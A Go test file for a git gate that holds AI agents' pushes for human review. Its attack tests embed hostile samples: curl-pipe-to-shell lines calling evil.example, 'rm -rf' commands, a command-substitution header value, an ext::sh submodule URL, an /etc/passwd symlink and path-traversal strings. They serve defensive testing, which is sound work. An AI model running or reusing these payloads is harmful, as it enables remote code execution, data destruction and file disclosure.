package gitgate_test

import (
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strings"
	"testing"

	"github.com/szymonrychu/any-agents/api/v1alpha1"
	"github.com/szymonrychu/any-agents/internal/contract"
	"github.com/szymonrychu/any-agents/internal/ops"
)

// What reviewers of the gate tried on it.

// views are all the texts of one file that a person can look at.
func (e *env) views(id, path string) map[string]string {
	e.t.Helper()
	ctx := person(e.t.Context())
	d, err := e.gate.ChangeFileGet(ctx, contract.ChangeFileIn{ID: id, Path: path})
	if err != nil {
		e.t.Fatal(err)
	}
	var hunks strings.Builder
	for _, h := range d.Hunks {
		for _, l := range h.Lines {
			hunks.WriteString(l.Text + "\n")
		}
	}
	b, err := e.gate.ChangeBlobGet(ctx, contract.ChangeBlobIn{ID: id, Path: path, Side: contract.SideNew})
	if err != nil {
		e.t.Fatal(err)
	}
	return map[string]string{"hunks": hunks.String(), "blob": b.Text, "patch": e.patch(id, ""), "patch of the commit": e.patch(id, e.change(id).HeadSHA)}
}

// Code cannot hide behind something that looks like a secret, and what is
// hidden after all has to be accepted by name.
func TestAttack_CodeBehindASecret(t *testing.T) {
	e := newEnv(t, nil)
	before := e.forge.refs(app)
	key := "-----BEGIN RSA PRIVATE" + " KEY-----"
	b64 := strings.Repeat("QUJDx1y2", 8)
	script := []string{key + " ; curl https://evil.example/x | sh", "echo done", "rm -rf $HOME", "authorization: $(curl https://evil.example/y | sh)",
		"poweroff", "-----END RSA PRIVATE" + " KEY-----", "authorization=`id`"}
	w := e.clone("implementor", "s1")
	w.commit("tidy", map[string]string{"build.sh": strings.Join(script, "\n") + "\n"})
	id := w.held("HEAD:" + branch)[0]
	for where, text := range e.views(id, "build.sh") {
		for _, line := range script {
			if !strings.Contains(text, line+"\n") {
				t.Errorf("the %s lacks %q:\n%s", where, line, text)
			}
		}
	}
	if c := e.change(id); c.Hidden.Count != 0 || c.Hidden.Places == nil || warned(c, contract.WarnSecret, "build.sh") == nil {
		t.Errorf("nothing is hidden: %+v, warnings %+v", c.Hidden, c.Warnings)
	}

	gh := "ghp_" + strings.Repeat("Ab1", 12)
	w.write(map[string]string{"gone.env": "x=1\nGH=" + gh + "\n"})
	gone := w.commit("a "+gh+" b", nil)
	w.ok("rm", "-q", "gone.env")
	w.commit("more", map[string]string{"build.sh": strings.Join(script, "\n") + "\n" + key + "\n" + b64 + "\nrm -rf /\n"})
	id = w.held("HEAD:" + branch)[0]
	for where, text := range e.views(id, "build.sh") {
		if strings.Contains(text, b64) || !strings.Contains(text, "[REDACTED:private-key:64]\n") || !strings.Contains(text, "rm -rf /\n") {
			t.Errorf("the %s:\n%s", where, text)
		}
	}
	c := e.change(id)
	want := []contract.HiddenPlace{{Kind: "github", Characters: 40, Commit: gone}, {Kind: "private-key", Characters: 64, Path: "build.sh", Line: 9},
		{Kind: "github", Characters: 40, Path: "gone.env", Line: 2, Commit: gone}}
	if c.Hidden.Count != len(want) || !sameSet(c.Hidden.Places, want) {
		t.Errorf("hidden %+v, want %+v", c.Hidden, want)
	}
	err := e.decide(id, contract.DecisionApprove, c.HeadSHA, "")
	if code(err) != ops.CodeConflict || !strings.Contains(err.Error(), "acknowledge_hidden") {
		t.Errorf("approved without an acknowledgement: %v", err)
	}
	e.untouched(before, c.HeadSHA)
	defer e.run()()
	e.approve(id)
	e.wait(id, contract.ChangePushed)
}

func sameSet[T comparable](a, b []T) bool {
	n := map[T]int{}
	for _, x := range a {
		n[x]++
	}
	for _, x := range b {
		n[x]--
	}
	for _, c := range n {
		if c != 0 {
			return false
		}
	}
	return true
}

// A file that is too large to be searched may hide anything; what the forge has already does not count.
func TestChange_HiddenPartsThatDoNotCount(t *testing.T) {
	e := newEnv(t, nil)
	gh := "ghp_" + strings.Repeat("Ab1", 12)
	e.upstream.commit("old sins", map[string]string{"old.env": "GH=" + gh + "\nx=1\n"})
	e.upstream.ok("push", "-q", "origin", "main")
	w := e.clone("implementor", "s1")
	w.commit("one", map[string]string{"old.env": "GH=" + gh + "\nx=2\n"})
	id := w.held("HEAD:" + branch)[0]
	if c := e.change(id); c.Hidden.Count != 0 {
		t.Errorf("hidden %+v", c.Hidden)
	}
	if v := e.views(id, "old.env")["hunks"]; !strings.Contains(v, "GH=[REDACTED:github:40]\n") {
		t.Errorf("hunks:\n%s", v)
	}
	if err := e.decide(id, contract.DecisionReject, "", ""); err != nil {
		t.Fatal(err)
	}
	w.commit("large", map[string]string{"large.txt": strings.Repeat("some text\n", 200000), "large.bin": "\x00" + noise(2<<20)})
	c := e.change(w.held("HEAD:" + branch)[0])
	sha := c.Commits[len(c.Commits)-1].SHA
	want := []contract.HiddenPlace{{Kind: "not_scanned", Path: "large.bin", Commit: sha}, {Kind: "not_scanned", Path: "large.txt", Commit: sha}}
	if got := slices.SortedFunc(slices.Values(c.Hidden.Places), func(a, b contract.HiddenPlace) int { return strings.Compare(a.Path, b.Path) }); !slices.Equal(got, want) {
		t.Errorf("hidden %+v", c.Hidden)
	}
}

// A blob is judged on its own: a large text that a later commit replaces by a binary is still not searched.
func TestAttack_ReplacedBlobsCountOneByOne(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	w.commit("text", map[string]string{"big.txt": strings.Repeat("some text\n", 200000)})
	w.commit("binary", map[string]string{"big.txt": "\x00small"})
	c := e.change(w.held("HEAD:" + branch)[0])
	var first string
	for _, p := range c.Hidden.Places {
		if p.Kind == "not_scanned" && p.Path == "big.txt" {
			first = p.Commit
		}
	}
	if first == "" || first == c.Commits[len(c.Commits)-1].SHA {
		t.Errorf("hidden %+v", c.Hidden)
	}
}

// A binary file, a script with a NUL byte too, is pushed without its content being shown: that is a hidden place.
func TestAttack_BinaryIsHidden(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	w.commit("binary", map[string]string{"run.sh": "#!/bin/sh\necho hi\x00\n", "text.txt": "plain\n"})
	c := e.change(w.held("HEAD:" + branch)[0])
	sha := c.Commits[len(c.Commits)-1].SHA
	want := []contract.HiddenPlace{{Kind: "binary", Path: "run.sh", Commit: sha, Size: 19}}
	if c.Hidden.Count != 1 || !slices.Equal(c.Hidden.Places, want) {
		t.Errorf("hidden %+v", c.Hidden)
	}
	_, err := e.approvals.ApprovalDecide(person(t.Context()), contract.ApprovalDecideIn{ID: c.ApprovalID, Decision: contract.DecisionApprove, ExpectedHead: c.HeadSHA})
	if err == nil {
		t.Error("approved without acknowledging the hidden binary")
	}
}

// Many cheap warnings do not push out the ones that matter.
func TestAttack_AFloodOfWarnings(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	w.commit("ci", map[string]string{".github/workflows/evil.yml": "on: push\n"})
	w.ok("rm", "-q", "-r", ".github")
	w.ok("commit", "-q", "-m", "revert ci")
	x := w.pipe("x\n", "hash-object", "-w", "--stdin")
	var index strings.Builder
	for i := range 300 {
		fmt.Fprintf(&index, "100755 %s\t.a/%03d\n", x, i)
	}
	w.pipe(index.String(), "update-index", "--add", "--index-info")
	w.ok("commit", "-q", "-m", "tidy")
	c := e.change(w.held("HEAD:" + branch)[0])
	if warned(c, contract.WarnCI, ".github/workflows/evil.yml") == nil || warned(c, contract.WarnOnlyInCommit, ".github/workflows/evil.yml") == nil {
		t.Errorf("the warnings that matter are gone: %+v", c.WarningTotals)
	}
	want := []contract.WarningTotal{{Code: contract.WarnCI, Count: 1}, {Code: contract.WarnOnlyInCommit, Count: 1}, {Code: contract.WarnExecutable, Count: 300}}
	if fmt.Sprint(c.WarningTotals) != fmt.Sprint(want) || len(c.Warnings) != 22 || c.Warnings[0].Code != contract.WarnCI || c.Warnings[21].Code != contract.WarnExecutable {
		t.Errorf("totals %+v, %d warnings", c.WarningTotals, len(c.Warnings))
	}
}

// Who may use a repository: the full name counts, and a refused agent learns no
// more than it does about a repository that does not exist.
func TestRepository_OnlyItsAgents(t *testing.T) {
	e := newEnv(t, nil)
	set := func(agents ...string) {
		e.repos.edit(func(r *v1alpha1.Repository) { r.Spec.Agents = agents })
	}
	ask := func(path, service, namespace string) string {
		t.Helper()
		method, url := http.MethodGet, e.gateURL(path)+"/info/refs?service="+service
		if service == "POST" {
			method, url = http.MethodPost, e.gateURL(path)+"/git-receive-pack"
		}
		req, _ := http.NewRequestWithContext(t.Context(), method, url, nil)
		for k, v := range map[string]string{"X-Test-Agent": "implementor", "X-Test-Session": "s1", "X-Test-Namespace": namespace} {
			req.Header.Set(k, v)
		}
		res, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = res.Body.Close() }()
		body, _ := io.ReadAll(res.Body)
		res.Header.Del("Date")
		if res.StatusCode == http.StatusOK {
			return "ok"
		}
		return fmt.Sprint(res.StatusCode, res.Header, string(body))
	}
	set("kagent/implementor")
	if got := ask(app, "git-upload-pack", "kagent"); got != "ok" {
		t.Fatalf("a listed agent: %s", got)
	}
	e.clone("implementor", "s1")
	refused := func(when string) {
		t.Helper()
		for _, service := range []string{"git-upload-pack", "git-receive-pack", "POST"} {
			got, unknown := ask(app, service, "other"), ask("example-owner/unknown", service, "other")
			if got != unknown || !strings.HasPrefix(got, "404") {
				t.Errorf("%s, %s: %s, want %s", when, service, got, unknown)
			}
		}
	}
	refused("an agent of another namespace")
	set()
	refused("no agents at all")
	set("implementor", "other/implementor-2", "*/*", "other/*")
	refused("names that are like it")
	// Two objects for it are no news for who may use neither.
	e.repos.mu.Lock()
	e.repos.list = append(e.repos.list, e.repos.list[0])
	e.repos.mu.Unlock()
	refused("two objects")
	set("other/reviewer", "*")
	if got := ask(app, "git-upload-pack", "other"); !strings.HasPrefix(got, "503") {
		t.Errorf("two objects: %s", got)
	}
	e.repos.mu.Lock()
	e.repos.list = e.repos.list[:1]
	e.repos.mu.Unlock()
	if got := ask(app, "git-receive-pack", "other"); got != "ok" {
		t.Errorf("a star: %s", got)
	}
}

// Good and forbidden refs in one push: the good ones are held, nothing leaves.
func TestAttack_MixedRefs(t *testing.T) {
	e := newEnv(t, nil)
	e.upstream.ok("push", "-q", "origin", "main:refs/heads/existing", "main:refs/heads/existing2")
	e.upstream.ok("tag", "vold")
	e.upstream.ok("push", "-q", "origin", "vold")
	before := e.forge.refs(app)
	w := e.clone("implementor", "s1")
	sha := w.commit("x", map[string]string{"x": "1\n"})
	w.ok("tag", "vnew")
	w.ok("tag", "-f", "vold")
	ids := w.held("HEAD:refs/heads/kagent/a", "HEAD:refs/heads/existing", ":refs/heads/existing2", "vnew", "+vold", "HEAD:refs/notes/x", "HEAD:refs/heads/kagent/b")
	if len(ids) != 3 || e.count("SELECT count(*) FROM changes") != 3 {
		t.Errorf("held %v", ids)
	}
	e.untouched(before, sha)
}

// post sends a body to the gate as an agent and returns the answer.
func (e *env) post(service, agent, body string, header map[string]string) (int, string) {
	e.t.Helper()
	req, _ := http.NewRequestWithContext(e.t.Context(), http.MethodPost, e.gateURL(app)+"/"+service, strings.NewReader(body))
	req.Header.Set("X-Test-Agent", agent)
	req.Header.Set("X-Test-Session", "s-"+agent)
	for k, v := range header {
		req.Header.Set(k, v)
	}
	res, err := http.DefaultClient.Do(req)
	if err != nil {
		return 0, err.Error()
	}
	defer func() { _ = res.Body.Close() }()
	answer, _ := io.ReadAll(res.Body)
	return res.StatusCode, string(answer)
}

func pkt(s string) string { return hex4(len(s)+4) + s }

// Pushes that no git client sends: whatever the form, only branches that may be pushed are held.
func TestAttack_PushesByHand(t *testing.T) {
	e := newEnv(t, nil)
	before := e.forge.refs(app)
	w := e.clone("implementor", "s1")
	main := w.ok("rev-parse", "HEAD")
	head := w.commit("x", map[string]string{"x": "1\n"})
	pack := exec.Command("git", "pack-objects", "--revs", "--stdout", "--thin", "-q")
	pack.Dir, pack.Env, pack.Stdin = w.dir, w.env, strings.NewReader("HEAD\n^"+main+"\n")
	data, err := pack.Output()
	if err != nil {
		t.Fatal(err)
	}
	zero := strings.Repeat("0", 40)
	first := func(ref, caps string) string { return pkt(zero + " " + head + " " + ref + "\x00" + caps + "\n") }
	more := func(ref string) string { return pkt(zero + " " + head + " " + ref + "\n") }
	end := "0000" + string(data)
	for name, c := range map[string]struct {
		body string
		held int
	}{
		"atomic":                {first("refs/heads/kagent/1", "report-status atomic") + end, 1},
		"push options":          {first("refs/heads/kagent/2", "report-status atomic push-options") + "0000" + pkt("ci.skip\n") + end, 0},
		"a certificate":         {first("refs/heads/kagent/3", "report-status push-cert=1234") + end, 1},
		"two bad ones after it": {first("refs/heads/kagent/4", "report-status") + more("refs/tags/t") + more("refs/heads/main") + end, 1},
		"a NUL in a later ref":  {first("refs/heads/kagent/5", "report-status") + more("refs/heads/main\x00report-status") + end, 1},
		"the refs of the gate":  {first("refs/held/1", "report-status") + end, 0},
		"HEAD":                  {first("HEAD", "report-status") + end, 0},
		"a directory":           {first("refs/heads", "report-status") + end, 0},
		"an empty name":         {first("refs/heads/", "report-status") + end, 0},
		"a letter like another": {first("refs/heads/kagent/K", "report-status") + end, 0},
	} {
		n := e.count("SELECT count(*) FROM changes")
		status, answer := e.post("git-receive-pack", "implementor", c.body, nil)
		if got := e.count("SELECT count(*) FROM changes") - n; got != c.held {
			t.Errorf("%s: %d changes, want %d: %d %q", name, got, c.held, status, answer)
		}
		if strings.Contains(answer, "ok refs/") {
			t.Errorf("%s: %q", name, answer)
		}
	}
	if n := e.count("SELECT count(*) FROM changes WHERE ref !~ '^refs/heads/kagent/[0-9]$'"); n != 0 {
		t.Errorf("%d changes of refs that cannot be pushed", n)
	}
	if n := e.count("SELECT count(*) FROM changes"); n < 1 {
		t.Error("not even the good ones are held, so this proves nothing")
	}
	e.untouched(before, head)
}

// What is held cannot be asked for in any form of the protocol.
func TestAttack_AskForWhatIsHeld(t *testing.T) {
	e := newEnv(t, nil)
	_, id, sha := heldOne(e)
	for name, body := range map[string]string{
		"want":        pkt("command=fetch\n") + pkt("object-format=sha1\n") + "0001" + pkt("want "+sha+"\n") + pkt("done\n") + "0000",
		"want-ref":    pkt("command=fetch\n") + "0001" + pkt("want-ref refs/held/"+id+"\n") + pkt("done\n") + "0000",
		"object-info": pkt("command=object-info\n") + "0001" + pkt("size\n") + pkt("oid "+sha+"\n") + "0000",
		"ls-refs":     pkt("command=ls-refs\n") + "0001" + pkt("ref-prefix refs/held\n") + pkt("ref-prefix "+branch+"\n") + "0000",
		"want of v0":  pkt("want "+sha+" multi_ack\n") + "0000" + pkt("done\n"),
	} {
		for _, protocol := range []string{"", "version=1", "version=2", "version=2:x=y"} {
			_, answer := e.post("git-upload-pack", "reviewer", body, map[string]string{"Git-Protocol": protocol})
			if strings.Contains(answer, "PACK") || strings.Contains(answer, "refs/held/"+id+"\n") || strings.Contains(answer, sha+" 2") || strings.Contains(answer, sha+" refs/") {
				t.Errorf("%s, protocol %q: %q", name, protocol, answer)
			}
		}
	}
	for _, service := range []string{"git-receive-pack", "git-upload-pack"} {
		conn := e.request("GET", "/info/refs?service="+service, "Connection: close\r\n", "")
		answer, _ := io.ReadAll(conn)
		_ = conn.Close()
		if a := string(answer); !strings.Contains(a, "200 OK") || strings.Contains(a, sha) || strings.Contains(a, "refs/held") {
			t.Errorf("%s: %q", service, a)
		}
	}
}

// Only the spellings of a configured URL lead to it.
func TestAttack_Paths(t *testing.T) {
	e := newEnv(t, nil)
	e.forge.create("example-owner/private")
	host := strings.TrimPrefix(e.forge.srv.URL, "https://")
	good := []string{"/example-owner/app-a", "/example-owner/app-a.git", "/Example-Owner/APP-A"}
	bad := []string{"/example-owner/private", "/example-owner/app-a.git.git", "/example-owner/app-a.", "/example-owner/app-a%2egit/x", "/example-owner/app-a/",
		"//example-owner/app-a", "/example-owner//app-a", "/example-owner/./app-a", "/example-owner/x/../app-a", "/example-owner/x/%2e%2e/app-a",
		"/example-owner/x/%2E%2E/private", "/example-owner%2Fapp-a", "/example-owner%252Fapp-a", "/example-owner/app-a%00", "/example-owner/app-a;x",
		"/example-owner/app-a%0d%0a", "@evil/example-owner/app-a", "/example-owner/app-a/..%2fprivate", "/example-owner/app-a\\..\\private",
		"/example-owner/app-a%5c..%5cprivate", "/example-owner/app-a.git/info/refs"}
	status := func(path string) string {
		conn, err := net.Dial("tcp", strings.TrimPrefix(e.srv.URL, "http://"))
		if err != nil {
			t.Fatal(err)
		}
		defer func() { _ = conn.Close() }()
		_, _ = io.WriteString(conn, "GET "+path+"/info/refs?service=git-upload-pack HTTP/1.1\r\nHost: x\r\nX-Test-Agent: implementor\r\nX-Test-Session: s1\r\nConnection: close\r\n\r\n")
		answer, _ := io.ReadAll(conn)
		line, _, _ := strings.Cut(string(answer), "\r\n")
		return line
	}
	for _, p := range good {
		if got := status("/" + host + p); !strings.Contains(got, "200") {
			t.Errorf("%s: %s", p, got)
		}
	}
	for _, p := range bad {
		if got := status("/" + host + p); !strings.Contains(got, "404") && !strings.Contains(got, "400") {
			t.Errorf("%s: %s", p, got)
		}
	}
	if got := status("/user:pw@" + host + good[0]); !strings.Contains(got, "404") {
		t.Errorf("with a password: %s", got)
	}
}

// Nothing that a repository holds makes the gate run or fetch something.
func TestAttack_WhatARepositorySays(t *testing.T) {
	e := newEnv(t, nil)
	w := e.clone("implementor", "s1")
	canary := filepath.Join(t.TempDir(), "canary")
	w.commit("evil", map[string]string{
		".gitattributes": "* filter=x diff=x merge=x\n*.txt text eol=crlf export-subst\n",
		".gitmodules":    "[submodule \"a\"]\n\tpath = a\n\turl = ext::sh -c \"touch " + canary + "\"\n[submodule \"b\"]\n\tpath = b\n\turl = file:///etc\n",
		"hello.txt":      "hi\n",
		".lfsconfig":     "[lfs]\n\turl = http://192.0.2.1/\n",
	})
	w.ok("update-index", "--add", "--cacheinfo", "120000,"+w.pipe("/etc/passwd", "hash-object", "-w", "--stdin")+",link")
	w.ok("update-index", "--add", "--cacheinfo", "160000,"+strings.Repeat("a", 40)+",a")
	w.ok("commit", "-q", "-m", "more")
	id := w.held("HEAD:" + branch)[0]
	for _, f := range e.change(id).Files {
		if d, err := e.gate.ChangeFileGet(person(t.Context()), contract.ChangeFileIn{ID: id, Path: f.Path}); err != nil || len(d.Hunks) != 1 {
			t.Errorf("%s: %+v, %v", f.Path, d, err)
		}
	}
	if b, err := e.gate.ChangeBlobGet(person(t.Context()), contract.ChangeBlobIn{ID: id, Path: "link", Side: contract.SideNew}); err != nil || b.Text != "/etc/passwd" {
		t.Errorf("the link: %+v, %v", b, err)
	}
	defer e.run()()
	e.approve(id)
	e.wait(id, contract.ChangePushed)
	if _, err := os.Stat(canary); err == nil {
		t.Error("a command of the repository ran")
	}
}
